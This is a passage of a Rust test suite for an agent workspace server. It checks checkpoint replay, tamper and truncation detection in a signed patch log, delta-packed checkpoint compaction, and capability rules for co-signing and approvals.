                    .select_affected_witnesses(&server.repo.graph, &changed);
                let scanned = server
                    .repo
                    .graph
                    .select_affected_witnesses(&changed, &flat);
                assert_eq!(indexed.witnesses, scanned);
            }
        };

        assert!(!ws.repo.registered_witnesses.contains_id("w_alpha_old"));
        assert!(ws.repo.registered_witnesses.contains_id("w_global"));
        assert!(ws.repo.registered_witnesses.contains_id("w_bad"));
        assert!(ws.repo.registered_witnesses.contains_id("w_alpha_new"));
        assert_index_matches_scan(&ws);

        ws.persist_all().unwrap();
        drop(ws);

        let mut reloaded = KetWorkspaceServer::new(
            src_dir.path(),
            Some(store_dir.path().to_path_buf()),
            McpProfile::Full,
        )
        .unwrap();
        assert_eq!(reloaded.checkpoint_replayed_from, 3);
        assert!(!reloaded.repo.registered_witnesses.contains_id("w_alpha_old"));
        assert!(reloaded.repo.registered_witnesses.contains_id("w_global"));
        assert!(reloaded.repo.registered_witnesses.contains_id("w_bad"));
        assert!(reloaded.repo.registered_witnesses.contains_id("w_alpha_new"));
        assert_index_matches_scan(&reloaded);

        let excise = signed_call(
            &mut reloaded,
            "ket_excise_actor",
            json!({ "actorId": "compromised", "requesterId": "alice" }),
            &alice,
        );
        assert_eq!(excise["ok"], true);
        assert!(!reloaded.repo.registered_witnesses.contains_id("w_bad"));
        assert!(!reloaded.repo.registered_witnesses.contains_id("w_alpha_old"));
        assert!(reloaded.repo.registered_witnesses.contains_id("w_global"));
        assert!(reloaded.repo.registered_witnesses.contains_id("w_alpha_new"));
        assert_index_matches_scan(&reloaded);

        let changed_beta: std::collections::BTreeSet<String> = ["fn_m_beta".to_string()].into();
        let beta_sel = reloaded
            .repo
            .select_affected_witnesses(&reloaded.repo.graph, &changed_beta);
        assert_eq!(
            beta_sel.witnesses.iter().map(|w| w.id.as_str()).collect::<Vec<_>>(),
            vec!["w_global"]
        );
        assert_eq!(beta_sel.examined_candidates, 1);

        drop(reloaded);

        let reloaded_after_excise = KetWorkspaceServer::new(
            src_dir.path(),
            Some(store_dir.path().to_path_buf()),
            McpProfile::Full,
        )
        .unwrap();
        assert!(!reloaded_after_excise
            .repo
            .registered_witnesses
            .contains_id("w_bad"));
        assert!(!reloaded_after_excise
            .repo
            .registered_witnesses
            .contains_id("w_alpha_old"));
        assert!(reloaded_after_excise
            .repo
            .registered_witnesses
            .contains_id("w_global"));
        assert!(reloaded_after_excise
            .repo
            .registered_witnesses
            .contains_id("w_alpha_new"));
        assert_index_matches_scan(&reloaded_after_excise);
    }

    #[test]
    fn verified_prefix_fast_path_restarts_preserves_stale_parents_and_replays_short_suffix() {
        let src_dir = tempfile::tempdir().unwrap();
        let store_dir = tempfile::tempdir().unwrap();
        fs::write(
            src_dir.path().join("m.ts"),
            "export function f(): number { return 0; }\n",
        )
        .unwrap();

        let mut ws = KetWorkspaceServer::new(
            src_dir.path(),
            Some(store_dir.path().to_path_buf()),
            McpProfile::Full,
        )
        .unwrap();
        attach_oxc_fallback_if_no_tsc(&mut ws);
        let a_kp = ActorKeyPair::generate("a").unwrap();
        let b_kp = ActorKeyPair::generate("b").unwrap();
        for (actor, kp) in [("a", &a_kp), ("b", &b_kp)] {
            ws.register_public_key_agent(
                actor,
                &kp.public_key_b64,
                CapabilityPolicy {
                    allowed_nodes: vec!["*".to_string()],
                    allow_new_network_effect: false,
                    allow_new_db_effect: false,
                    protected_witnesses: vec![],
                    ..CapabilityPolicy::default()
                },
            );
        }

        let mut landed_ids = Vec::new();
        for i in 1..=5 {
            let req = sign_edit(
                &mut ws,
                &a_kp,
                json!({
                    "actorId": "a",
                    "module": "m",
                    "symbol": "f",
                    "code": format!("export function f(): number {{ return {i}; }}"),
                }),
            );
            let res = ws.call_tool("ket_land", &req).unwrap();
            assert_eq!(res["status"], "collapsed", "{res}");
            landed_ids.push(res["patchId"].as_str().unwrap().to_string());
        }
        ws.persist_all().unwrap();
        let checkpoint_root = ws.repo.graph.merkle_root_hex();
        let checkpoint_dag = ws.repo.dag.clone();
        drop(ws);

        let mut reopened = KetWorkspaceServer::new(
            src_dir.path(),
            Some(store_dir.path().to_path_buf()),
            McpProfile::Full,
        )
        .unwrap();
        attach_oxc_fallback_if_no_tsc(&mut reopened);
        assert!(reopened.startup_timings.used_prefix_cache);
        assert_eq!(reopened.checkpoint_replayed_from, 5);
        assert_eq!(reopened.log.entries.prefix_len(), 5);
        assert!(reopened.log.entries.suffix().is_empty());
        assert_eq!(reopened.log.entries.len(), 5);
        assert_eq!(reopened.repo.graph.merkle_root_hex(), checkpoint_root);
        assert_eq!(reopened.repo.dag, checkpoint_dag);

        let dangling = sign_edit(
            &mut reopened,
            &b_kp,
            json!({
                "actorId": "b",
                "module": "m",
                "symbol": "f",
                "code": "export function f(): number { return 77; }",
            }),
        );
        let mut bad_parent = dangling;
        bad_parent["parents"] = json!(["nonexistent_parent"]);
        assert!(reopened
            .call_tool("ket_land", &bad_parent)
            .unwrap_err()
            .contains("causal parent"));

        let stale = sign_edit(
            &mut reopened,
            &b_kp,
            json!({
                "actorId": "b",
                "module": "m",
                "symbol": "f",
                "baseFrontier": "F1",
                "parents": [landed_ids[0]],
                "code": "export function f(): number { return 88; }",
            }),
        );
        let stale_res = reopened.call_tool("ket_land", &stale).unwrap();
        assert_eq!(stale_res["status"], "superposition", "{stale_res}");
        drop(reopened);

        let mut ws_suffix = KetWorkspaceServer::new(
            src_dir.path(),
            Some(store_dir.path().to_path_buf()),
            McpProfile::Full,
        )
        .unwrap();
        attach_oxc_fallback_if_no_tsc(&mut ws_suffix);
        ws_suffix.repo.active_superpositions.clear();
        ws_suffix.repo.active_causal_conflicts.clear();
        ws_suffix.repo.pending_patches.clear();
        ws_suffix.persist_all().unwrap();
        let saved_latest_json = fs::read(store_dir.path().join(".ket/checkpoints/latest.json")).unwrap();
        let saved_latest_pack = fs::read(store_dir.path().join(".ket/checkpoints/latest.pack")).unwrap();
        let saved_latest_prefix =
            fs::read(store_dir.path().join(".ket/checkpoints/latest.prefix")).unwrap();

        for i in 6..=8 {
            let req = sign_edit(
                &mut ws_suffix,
                &a_kp,
                json!({
                    "actorId": "a",
                    "module": "m",
                    "symbol": "f",
                    "code": format!("export function f(): number {{ return {i}; }}"),
                }),
            );
            let res = ws_suffix.call_tool("ket_land", &req).unwrap();
            assert_eq!(res["status"], "collapsed", "{res}");
        }
        let final_root = ws_suffix.repo.graph.merkle_root_hex();
        let final_frontier = ws_suffix.repo.frontier_id();
        drop(ws_suffix);

        fs::write(
            store_dir.path().join(".ket/checkpoints/latest.json"),
            saved_latest_json,
        )
        .unwrap();
        fs::write(
            store_dir.path().join(".ket/checkpoints/latest.pack"),
            saved_latest_pack,
        )
        .unwrap();
        fs::write(
            store_dir.path().join(".ket/checkpoints/latest.prefix"),
            saved_latest_prefix,
        )
        .unwrap();

        let replayed = KetWorkspaceServer::new(
            src_dir.path(),
            Some(store_dir.path().to_path_buf()),
            McpProfile::Full,
        )
        .unwrap();
        assert!(replayed.startup_timings.used_prefix_cache);
        assert_eq!(replayed.checkpoint_replayed_from, 5);
        assert_eq!(replayed.log.entries.prefix_len(), 5);
        assert_eq!(replayed.log.entries.suffix().len(), 3);
        assert_eq!(replayed.log.entries.len(), 8);
        assert_eq!(replayed.repo.frontier_id(), final_frontier);
        assert_eq!(replayed.repo.graph.merkle_root_hex(), final_root);
        assert!(replayed.log.verify_integrity(Some(&replayed.keys)).ok);
    }

    #[test]
    fn verified_prefix_strictly_falls_back_on_mismatch_and_fails_closed_on_log_corruption() {
        let src_dir = tempfile::tempdir().unwrap();
        let store_dir = tempfile::tempdir().unwrap();
        fs::write(
            src_dir.path().join("m.ts"),
            "export function f(): number { return 0; }\n",
        )
        .unwrap();

        let mut ws = KetWorkspaceServer::new(
            src_dir.path(),
            Some(store_dir.path().to_path_buf()),
            McpProfile::Full,
        )
        .unwrap();
        attach_oxc_fallback_if_no_tsc(&mut ws);
        let key_a = ActorKeyPair::generate("a").unwrap();
        let key_op = ActorKeyPair::generate("operator").unwrap();
        ws.register_public_key_agent("a", &key_a.public_key_b64, CapabilityPolicy::default());
        ws.register_public_key_agent(
            "operator",
            &key_op.public_key_b64,
            CapabilityPolicy::operator_full(),
        );
        for i in 1..=3 {
            let res = signed_call(
                &mut ws,
                "ket_land",
                json!({
                    "actorId": "a",
                    "module": "m",
                    "symbol": "f",
                    "code": format!("export function f(): number {{ return {i}; }}"),
                }),
                &key_a,
            );
            assert_eq!(res["status"], "collapsed", "{res}");
        }
        ws.persist_all().unwrap();
        let expected_root = ws.repo.graph.merkle_root_hex();
        let expected_dag = ws.repo.dag.clone();
        drop(ws);

        let prefix_path = store_dir.path().join(".ket/checkpoints/latest.prefix");
        let manifest_path = store_dir.path().join(".ket/checkpoints/latest.json");
        let log_path = store_dir.path().join(".ket/log.jsonl");
        let good_prefix = fs::read(&prefix_path).unwrap();
        let good_manifest = fs::read(&manifest_path).unwrap();
        let good_log = fs::read(&log_path).unwrap();

        fs::write(&prefix_path, b"not-valid-prefix").unwrap();
        let corrupt_cache = KetWorkspaceServer::new(
            src_dir.path(),
            Some(store_dir.path().to_path_buf()),
            McpProfile::Full,
        )
        .unwrap();
        assert!(!corrupt_cache.startup_timings.used_prefix_cache);
        assert_eq!(corrupt_cache.checkpoint_replayed_from, 3);
        assert_eq!(corrupt_cache.repo.graph.merkle_root_hex(), expected_root);
        assert_eq!(corrupt_cache.repo.dag, expected_dag);

        fs::remove_file(&prefix_path).unwrap();
        let missing_cache = KetWorkspaceServer::new(
            src_dir.path(),
            Some(store_dir.path().to_path_buf()),
            McpProfile::Full,
        )
        .unwrap();
        assert!(!missing_cache.startup_timings.used_prefix_cache);
        assert_eq!(missing_cache.checkpoint_replayed_from, 3);
        assert_eq!(missing_cache.repo.graph.merkle_root_hex(), expected_root);

        fs::write(&prefix_path, &good_prefix).unwrap();
        let mut altered_manifest: Value = serde_json::from_slice(&good_manifest).unwrap();
        altered_manifest["prefixCacheSha512"] = json!("0".repeat(128));
        fs::write(
            &manifest_path,
            serde_json::to_vec(&altered_manifest).unwrap(),
        )
        .unwrap();
        let digest_mismatch = KetWorkspaceServer::new(
            src_dir.path(),
            Some(store_dir.path().to_path_buf()),
            McpProfile::Full,
        )
        .unwrap();
        assert!(!digest_mismatch.startup_timings.used_prefix_cache);
        assert_eq!(digest_mismatch.checkpoint_replayed_from, 3);
        fs::write(&manifest_path, &good_manifest).unwrap();

        let tampered_log = String::from_utf8(good_log.clone())
            .unwrap()
            .replacen("return 1", "return 9", 1);
        fs::write(&log_path, &tampered_log).unwrap();
        let tamper_err = KetWorkspaceServer::new(
            src_dir.path(),
            Some(store_dir.path().to_path_buf()),
            McpProfile::Full,
        )
        .unwrap_err();
        assert!(tamper_err.contains("tampered"), "{tamper_err}");

        let good_log_str = String::from_utf8(good_log.clone()).unwrap();
        let mut first_two = String::new();
        for line in good_log_str.lines().take(2) {
            first_two.push_str(line);
            first_two.push('\n');
        }
        fs::write(&log_path, &first_two).unwrap();
        let trunc_err = KetWorkspaceServer::new(
            src_dir.path(),
            Some(store_dir.path().to_path_buf()),
            McpProfile::Full,
        )
        .unwrap_err();
        assert!(trunc_err.contains("truncation"), "{trunc_err}");

        let mut bad_suffix = good_log.clone();
        bad_suffix.extend_from_slice(b"{\"schemaVersion\":1,\"index\":3}\n");
        fs::write(&log_path, &bad_suffix).unwrap();
        let suffix_err = KetWorkspaceServer::new(
            src_dir.path(),
            Some(store_dir.path().to_path_buf()),
            McpProfile::Full,
        )
        .unwrap_err();
        assert!(suffix_err.contains("Corrupt"), "{suffix_err}");

        let mut torn_suffix = good_log.clone();
        torn_suffix.extend_from_slice(b"{\"schemaVersion\":1,\"index\":");
        fs::write(&log_path, &torn_suffix).unwrap();
        let recovered_torn = KetWorkspaceServer::new(
            src_dir.path(),
            Some(store_dir.path().to_path_buf()),
            McpProfile::Full,
        )
        .unwrap();
        assert!(recovered_torn.startup_timings.used_prefix_cache);
        assert_eq!(recovered_torn.log.entries.len(), 3);
        assert_eq!(fs::read(&log_path).unwrap(), good_log);

        let mut ws_excise = KetWorkspaceServer::new(
            src_dir.path(),
            Some(store_dir.path().to_path_buf()),
            McpProfile::Full,
        )
        .unwrap();
        let genesis_root = ws_excise.genesis_graph.merkle_root_hex();
        assert_eq!(
            signed_call(
                &mut ws_excise,
                "ket_excise_actor",
                json!({"actorId": "a", "requesterId": "operator"}),
                &key_op,
            )["ok"],
            true
        );
        drop(ws_excise);

        fs::write(&manifest_path, &good_manifest).unwrap();
        fs::write(&prefix_path, &good_prefix).unwrap();
        let post_excise_mismatch = KetWorkspaceServer::new(
            src_dir.path(),
            Some(store_dir.path().to_path_buf()),
            McpProfile::Full,
        )
        .unwrap();
        assert!(!post_excise_mismatch.startup_timings.used_prefix_cache);
        assert_eq!(post_excise_mismatch.checkpoint_replayed_from, 0);
        assert_eq!(
            post_excise_mismatch.repo.graph.merkle_root_hex(),
            genesis_root
        );
    }

    #[test]
    #[ignore = "run release phase profiling with cargo test --release -p ket-daemon --lib benchmark_checkpoint_startup_phases -- --ignored --nocapture"]
    fn benchmark_checkpoint_startup_phases() {
        let run_case = |count: usize, suffix: usize, signed: bool| {
            let dir = tempfile::tempdir().unwrap();
            let mut ws = KetWorkspaceServer::new(dir.path(), None, McpProfile::Full).unwrap();
            let signer = signed.then(|| ActorKeyPair::generate("bench").unwrap());
            if let Some(ref kp) = signer {
                ws.register_public_key_agent(
                    "bench",
                    &kp.public_key_b64,
                    CapabilityPolicy {
                        allowed_nodes: vec!["*".into()],
                        allow_new_network_effect: false,
                        allow_new_db_effect: false,
                        protected_witnesses: vec![],
                        ..CapabilityPolicy::default()
                    },
                );
            }
            let make_patch = |i: usize, base: String, signer: Option<&ActorKeyPair>| {
                let op = if i == 0 {
                    ket_core::GraphOp::AddNode {
                        node: ket_core::SemanticNode {
                            id: "f0".into(),
                            module: "m".into(),
                            kind: ket_core::NodeKind::Function,
                            name: "f0".into(),
                            language: "rust".into(),
                            file_path: Some("src/m.rs".into()),
                            directive: None,
                            order_rank: Some(0),
                            leading_trivia: None,
                            previous_names: vec![],
                            exported: true,
                            is_default_export: false,
                            contract: ket_core::Contract {
                                signature: "pub fn f0() -> usize".into(),
                                behavior_tags: vec![],
                                signature_spans: vec![],
                            },
                            body: "pub fn @{self}() -> usize { 0 }".into(),
                            edges: vec![],
                            external_imports: ket_core::SharedExternalImports::default(),
                            symbol_spans: vec![],
                            span_indexed: false,
                            assumptions: vec![],
                            blob_ref: None,
            secret_metadata: None,
            confidentiality: None,
            source_layout: None,
                        },
                    }
                } else {
                    ket_core::GraphOp::MutateBody {
                        node_id: "f0".into(),
                        new_body: format!("pub fn @{{self}}() -> usize {{ {i} }}"),
                        new_edges: vec![],
                        new_symbol_spans: None,
                        new_blob_ref: None,
                    }
                };
                let mut p = ket_core::CausalPatch {
                    metadata: std::collections::BTreeMap::new(),
                    id: format!("p{i}"),
                    author: "bench".into(),
                    principal: None,
                    base_frontier: base,
                    parents: if i > 0 { vec![format!("p{}", i - 1)] } else { vec![] },
                    intent: "bench".into(),
                    goal_id: None,
                    read_deps: vec![],
                    assumes: vec![],
                    mutates: vec![op],
                    witnesses: vec![],
                    removed_witnesses: vec![],
                    co_signed: false,
                    authorization: None,
                    signature: None,
                };
                if let Some(kp) = signer {
                    ket_crypto::sign_patch(&mut p, kp).unwrap();
                }
                p
            };

            for i in 0..count {
                let p = make_patch(i, ws.repo.frontier_id(), signer.as_ref());
                ws.repo.replay_committed_patch(p.clone()).unwrap();
                ws.repo.frontier_snapshots.clear();
                ws.log.stage(p).unwrap();
            }
            ws.persist_all().unwrap();
            let saved_cp = fs::read(dir.path().join(".ket/checkpoints/latest.json")).unwrap();
            let saved_pack = fs::read(dir.path().join(".ket/checkpoints/latest.pack")).unwrap();
            let saved_prefix = fs::read(dir.path().join(".ket/checkpoints/latest.prefix")).unwrap();
            for j in 0..suffix {
                let i = count + j;
                let p = make_patch(i, ws.repo.frontier_id(), signer.as_ref());
                ws.repo.replay_committed_patch(p.clone()).unwrap();
                ws.repo.frontier_snapshots.clear();
                ws.log.stage(p).unwrap();
            }
            if suffix > 0 {
                ws.persist_all().unwrap();
                fs::write(dir.path().join(".ket/checkpoints/latest.json"), &saved_cp).unwrap();
                fs::write(dir.path().join(".ket/checkpoints/latest.pack"), &saved_pack).unwrap();
                fs::write(
                    dir.path().join(".ket/checkpoints/latest.prefix"),
                    &saved_prefix,
                )
                .unwrap();
            }
            let expected_root = ws.repo.graph.merkle_root_hex();
            drop(ws);

            let fast = KetWorkspaceServer::new(dir.path(), None, McpProfile::Full).unwrap();
            assert!(fast.startup_timings.used_prefix_cache);
            assert_eq!(fast.checkpoint_replayed_from, count);
            assert_eq!(fast.repo.graph.merkle_root_hex(), expected_root);
            println!(
                "FAST count={count} suffix={suffix} signed={signed} prefix_bytes={} {:?}",
                saved_prefix.len(),
                fast.startup_timings
            );
            drop(fast);

            fs::remove_file(dir.path().join(".ket/checkpoints/latest.prefix")).unwrap();
            let fallback = KetWorkspaceServer::new(dir.path(), None, McpProfile::Full).unwrap();
            assert!(!fallback.startup_timings.used_prefix_cache);
            assert_eq!(fallback.checkpoint_replayed_from, count);
            assert_eq!(fallback.repo.graph.merkle_root_hex(), expected_root);
            println!(
                "FALLBACK count={count} suffix={suffix} signed={signed} {:?}",
                fallback.startup_timings
            );
        };

        run_case(10_000, 0, false);
        run_case(10_000, 5, false);
        run_case(10_000, 0, true);
        run_case(10_000, 5, true);
        run_case(100_000, 0, false);
        run_case(100_000, 5, false);
    }

    #[test]
    fn delta_packed_checkpoints_write_only_k_nodes_compact_and_fall_back_on_corruption() {
        use ket_core::{Contract, NodeKind, SemanticNode};
        let store_dir = tempfile::tempdir().unwrap();
        let store = ContentObjectStore::open(store_dir.path()).unwrap();

        let mut nodes = Vec::new();
        for i in 0..64 {
            nodes.push(SemanticNode {
                id: format!("fn_m_{i}"),
                module: format!("m{}", i / 8).into(),
                kind: NodeKind::Function,
                name: format!("f_{i}"),
                language: "ts".into(),
                file_path: Some(format!("m{}.ts", i / 8).into()),
                directive: None,
                order_rank: Some((i64::from(i) + 1) * 100),
                leading_trivia: None,
                previous_names: vec![],
                exported: true,
                is_default_export: false,
                contract: Contract {
                    signature: format!("export function f_{i}(): number"),
                    behavior_tags: vec![],
                    signature_spans: vec![],
                },
                body: format!("export function @{{self}}(): number {{ return {i}; }}"),
                edges: vec![],
                external_imports: ket_core::SharedExternalImports::default(),
                symbol_spans: vec![],
                span_indexed: false,
                assumptions: vec![],
                blob_ref: None,
            secret_metadata: None,
            confidentiality: None,
            source_layout: None,
            });
        }
        let binary_payload = vec![0x00, 0xff, 0x13, 0x37, 0x42];
        let asset = ket_lang::try_asset_node_with_store(
            "logo.bin",
            &binary_payload,
            store.chunk_store(),
            None,
            &ket_lang::StorageCodecRegistry::default(),
        )
        .unwrap();
        let asset_id = asset.id.clone();
        nodes.push(asset);

        let g0 = SemanticGraph::new(nodes);
        let full_stats = store.write_checkpoint("F0", 0, 0, &g0).unwrap();
        assert!(!full_stats.is_delta);
        assert_eq!(full_stats.delta_chain_len, 0);
        let cp0 = store.load_raw_checkpoint("F0").unwrap().unwrap();

        let mut g1 = g0.clone();
        let mut n0 = g1.get_node("fn_m_0").unwrap().clone();
        n0.body = "export function @{self}(): number { return 1000; }".into();
        g1.upsert_node(n0);
        let (s1, cp1) = store
            .write_incremental_checkpoint_with_limit("F1", 1, 1, &g0, "F0", &cp0, &g1, 3)
            .unwrap();
        assert!(s1.is_delta);
        assert_eq!(s1.delta_chain_len, 1);
        assert_eq!(s1.new_blobs_written, 1);
        assert!(
            s1.bytes_written * 5 < full_stats.bytes_written,
            "delta write ({}) should be much smaller than full write ({})",
            s1.bytes_written,
            full_stats.bytes_written
        );

        let mut g2 = g1.clone();
        g2.upsert_node(SemanticNode {
            id: "fn_m_new".into(),
            module: "m0".into(),
            kind: NodeKind::Function,
            name: "f_new".into(),
            language: "ts".into(),
            file_path: Some("m0.ts".into()),
            directive: None,
            order_rank: Some(9999),
            leading_trivia: None,
            previous_names: vec![],
            exported: true,
            is_default_export: false,
            contract: Contract {
                signature: "export function f_new(): number".into(),
                behavior_tags: vec![],
                signature_spans: vec![],
            },
            body: "export function @{self}(): number { return 777; }".into(),
            edges: vec![],
            external_imports: ket_core::SharedExternalImports::default(),
            symbol_spans: vec![],
            span_indexed: false,
            assumptions: vec![],
            blob_ref: None,
            secret_metadata: None,
            confidentiality: None,
            source_layout: None,
        });
        let (s2, cp2) = store
            .write_incremental_checkpoint_with_limit("F2", 2, 2, &g1, "F1", &cp1, &g2, 3)
            .unwrap();
        assert!(s2.is_delta);
        assert_eq!(s2.delta_chain_len, 2);
        assert_eq!(s2.new_blobs_written, 1);

        let mut g3 = g2.clone();
        assert!(g3.remove_node("fn_m_1"));
        let (s3, cp3) = store
            .write_incremental_checkpoint_with_limit("F3", 3, 3, &g2, "F2", &cp2, &g3, 3)
            .unwrap();
        assert!(s3.is_delta);
        assert_eq!(s3.delta_chain_len, 3);
        assert_eq!(s3.new_blobs_written, 0);

        let raw_latest = store.load_raw_checkpoint("latest").unwrap().unwrap();
        assert_eq!(raw_latest.base_checkpoint.as_deref(), Some("F0"));
        assert_eq!(raw_latest.delta_packs, vec!["F1", "F2", "F3"]);
        let hydrated_delta = store.hydrate_graph(&raw_latest).unwrap();
        assert_eq!(hydrated_delta.merkle_root_hex(), g3.merkle_root_hex());
        assert!(hydrated_delta.get_node("fn_m_1").is_none());
        assert!(hydrated_delta.get_node("fn_m_new").is_some());
        assert_eq!(
            store
                .read_asset_bytes(hydrated_delta.get_node(&asset_id).unwrap())
                .unwrap(),
            binary_payload
        );

        let subset = store
            .hydrate_subset(
                &raw_latest,
                &["fn_m_0".into(), "fn_m_1".into(), "fn_m_5".into(), "fn_m_new".into()],
            )
            .unwrap();
        assert!(subset.get_node("fn_m_0").unwrap().body.contains("1000"));
        assert!(subset.get_node("fn_m_1").is_none());
        assert!(subset.get_node("fn_m_5").is_some());
        assert!(subset.get_node("fn_m_new").is_some());

        let mut g4 = g3.clone();
        let mut n2 = g4.get_node("fn_m_2").unwrap().clone();
        n2.body = "export function @{self}(): number { return 2000; }".into();
        g4.upsert_node(n2);
        let (s4, cp4) = store
            .write_incremental_checkpoint_with_limit("F4", 4, 4, &g3, "F3", &cp3, &g4, 3)
            .unwrap();
        assert!(!s4.is_delta, "exceeding chain limit must compact to a full base pack");
        assert_eq!(s4.delta_chain_len, 0);
        assert!(cp4.base_checkpoint.is_none());

        let mut g5 = g4.clone();
        let mut n3 = g5.get_node("fn_m_3").unwrap().clone();
        n3.body = "export function @{self}(): number { return 3000; }".into();
        g5.upsert_node(n3);
        let (s5, cp5) = store
            .write_incremental_checkpoint_with_limit("F5", 5, 5, &g4, "F4", &cp4, &g5, 3)
            .unwrap();
        assert!(s5.is_delta);
        assert_eq!(cp5.base_checkpoint.as_deref(), Some("F4"));
        assert_eq!(cp5.delta_packs, vec!["F5"]);

        let f5_pack = store_dir.path().join(".ket/checkpoints/F5.pack");
        let latest_pack = store_dir.path().join(".ket/checkpoints/latest.pack");
        let orig_f5_pack = fs::read(&f5_pack).unwrap();
        fs::write(&f5_pack, b"corrupt-delta-pack").unwrap();
        fs::write(&latest_pack, b"corrupt-latest-pack").unwrap();
        let hydrated_fallback = store.hydrate_graph(&cp5).unwrap();
        assert_eq!(hydrated_fallback.merkle_root_hex(), g5.merkle_root_hex());

        fs::write(&f5_pack, &orig_f5_pack).unwrap();
        fs::remove_file(store_dir.path().join(".ket/checkpoints/F4.pack")).unwrap();
        let hydrated_no_base_pack = store.hydrate_graph(&cp5).unwrap();
        assert_eq!(hydrated_no_base_pack.merkle_root_hex(), g5.merkle_root_hex());

        fs::write(&f5_pack, r#"{"schemaVersion":99,"merkleRootHex":"x"}"#).unwrap();
        let future_err = store.hydrate_graph(&cp5).unwrap_err();
        assert!(future_err.contains("schemaVersion"), "{future_err}");
    }

    #[test]
    fn capability_delegation_enforces_least_privilege_cosign_proposal_and_cert_subdelegation() {
        let src_dir = tempfile::tempdir().unwrap();
        let store_dir = tempfile::tempdir().unwrap();
        fs::write(
            src_dir.path().join("m.ts"),
            "export function pay(x: number): number { return x + 1; }\n",
        )
        .unwrap();
        fs::write(
            src_dir.path().join("n.ts"),
            "export function audit(x: number): number { return x; }\n",
        )
        .unwrap();
        let mut ws = KetWorkspaceServer::new(
            src_dir.path(),
            Some(store_dir.path().to_path_buf()),
            McpProfile::Full,
        )
        .unwrap();
        attach_oxc_fallback_if_no_tsc(&mut ws);

        let coder = ActorKeyPair::generate("coder-bot").unwrap();
        ws.register_public_key_agent(
            "coder-bot",
            &coder.public_key_b64,
            CapabilityPolicy {
                protected_witnesses: vec!["w_core_invariant".into()],
                ..CapabilityPolicy::default()
            },
        );
        let qa_bot = ActorKeyPair::generate("qa-bot").unwrap();
        ws.register_public_key_agent(
            "qa-bot",
            &qa_bot.public_key_b64,
            CapabilityPolicy {
                can_approve_proposals: true,
                can_approve_tracks: vec!["staging".into()],
                ..CapabilityPolicy::default()
            },
        );
        let sec_bot = ActorKeyPair::generate("sec-bot").unwrap();
        ws.register_public_key_agent(
            "sec-bot",
            &sec_bot.public_key_b64,
            CapabilityPolicy {
                can_approve_effects: true,
                can_approve_protected_witnesses: true,
                ..CapabilityPolicy::default()
            },
        );
        let release_bot = ActorKeyPair::generate("release-bot").unwrap();
        ws.register_public_key_agent(
            "release-bot",
            &release_bot.public_key_b64,
            CapabilityPolicy {
                can_approve_proposals: true,
                can_approve_tracks: vec!["prod".into()],
                can_excise_actors: true,
                ..CapabilityPolicy::default()
            },
        );
        let verifier_bot = ActorKeyPair::generate("verifier-bot").unwrap();
        ws.register_public_key_agent(
            "verifier-bot",
            &verifier_bot.public_key_b64,
            CapabilityPolicy {
                allow_protected_witness_edits: true,
                protected_witnesses: vec!["w_core_invariant".into()],
                ..CapabilityPolicy::default()
            },
        );
        assert!(ws.human_actors.is_empty());

        let net_code =
            "export function pay(x: number): number { void fetch('https://api.example'); return x + 2; }";
        let qa_attempt = ws
            .call_tool(
                "ket_land",
                &json!({
                    "actorId": "coder-bot",
                    "module": "m",
                    "symbol": "pay",
                    "code": net_code,
                    "cosignerId": "qa-bot",
                    "prepareOnly": true
                }),
            )
            .unwrap();
        assert_eq!(qa_attempt["status"], "security_rejected");
        assert!(
            qa_attempt["reason"]
                .as_str()
                .unwrap_or_default()
                .contains("canApproveEffects"),
            "{qa_attempt}"
        );

        let self_cosign = ws
            .call_tool(
                "ket_land",
                &json!({
                    "actorId": "sec-bot",
                    "module": "m",
                    "symbol": "pay",
                    "code": net_code,
                    "cosignerId": "sec-bot",
                    "prepareOnly": true
                }),
            )
            .unwrap();
        assert_eq!(self_cosign["status"], "security_rejected");
        assert!(
            self_cosign["reason"]
                .as_str()
                .unwrap_or_default()
                .contains("self-cosign"),
            "{self_cosign}"
        );

        let mut net_req = json!({
            "actorId": "coder-bot",
            "module": "m",
            "symbol": "pay",
            "code": net_code,
            "cosignerId": "sec-bot",
            "prepareOnly": true
        });
        let prep = ws.call_tool("ket_land", &net_req).unwrap();
        assert_eq!(prep["ok"], true, "{prep}");
        let mut patch: ket_core::CausalPatch =
            serde_json::from_value(prep["unsignedPatch"].clone()).unwrap();
        let mut auth: ket_core::LandingAuthorization =
            serde_json::from_value(prep["authorization"].clone()).unwrap();
        net_req["clientSignature"] = json!(ket_crypto::sign_patch(&mut patch, &coder).unwrap());
        net_req["cosignature"] =
            json!(ket_crypto::sign_landing_approval(&mut auth, &sec_bot).unwrap());
        net_req["prepareOnly"] = json!(false);
        let landed = ws.call_tool("ket_land", &net_req).unwrap();
        assert_eq!(landed["ok"], true, "{landed}");
        let landed_pid = landed["patchId"].as_str().unwrap().to_string();
        assert!(ws.log.verify_integrity(Some(&ws.keys)).ok);

        let created = signed_call(
            &mut ws,
            "ket_proposal_create",
            json!({
                "slug": "feat-agent-approved",
                "author": "coder-bot",
                "baseTrack": "prod",
                "patchIds": [landed_pid]
            }),
            &coder,
        );
        assert_eq!(created["ok"], true, "{created}");

        let qa_denied = signed_call(
            &mut ws,
            "ket_proposal_approve",
            json!({
                "slug": "feat-agent-approved",
                "approverId": "qa-bot"
            }),
            &qa_bot,
        );
        assert_eq!(qa_denied["status"], "security_rejected", "{qa_denied}");

        let rel_ok = signed_call(
            &mut ws,
            "ket_proposal_approve",
            json!({
                "slug": "feat-agent-approved",
                "approverId": "release-bot"
            }),
            &release_bot,
        );
        assert_eq!(rel_ok["ok"], true, "{rel_ok}");
        assert!(!ws.tracks.proposals.contains_key("feat-agent-approved"));
        assert_eq!(ws.tracks.tracks["prod"].patch_ids, [landed_pid]);
        assert_eq!(ws.tracks.tracks["prod"].frontier_index, 1);

        let mut p_drop = ket_core::CausalPatch {
            metadata: std::collections::BTreeMap::new(),
            id: "p_drop".into(),
            author: "coder-bot".into(),
            intent: "drop witness".into(),
            goal_id: None,
            base_frontier: "F1".into(),
            parents: vec![],
            assumes: vec![],
            mutates: vec![],
            witnesses: vec![],
            principal: None,
            signature: None,
            read_deps: vec![],
            removed_witnesses: vec!["w_core_invariant".into()],
            co_signed: false,
            authorization: None,
        };
        assert!(matches!(
            ket_crypto::authorize_patch(&ws.policies["coder-bot"], &p_drop),
            ket_crypto::AuthDecision::DeniedProtectedWitness { .. }
        ));
        assert_eq!(
            ket_crypto::authorize_patch(&ws.policies["verifier-bot"], &p_drop),
            ket_crypto::AuthDecision::Allowed
        );
        p_drop.co_signed = true;
        assert!(ket_crypto::authorize_cosigner(
            &ws.policies["coder-bot"],
            false,
            "sec-bot",
            &ws.policies["sec-bot"],
            &p_drop,
            "dev",
            false
        )
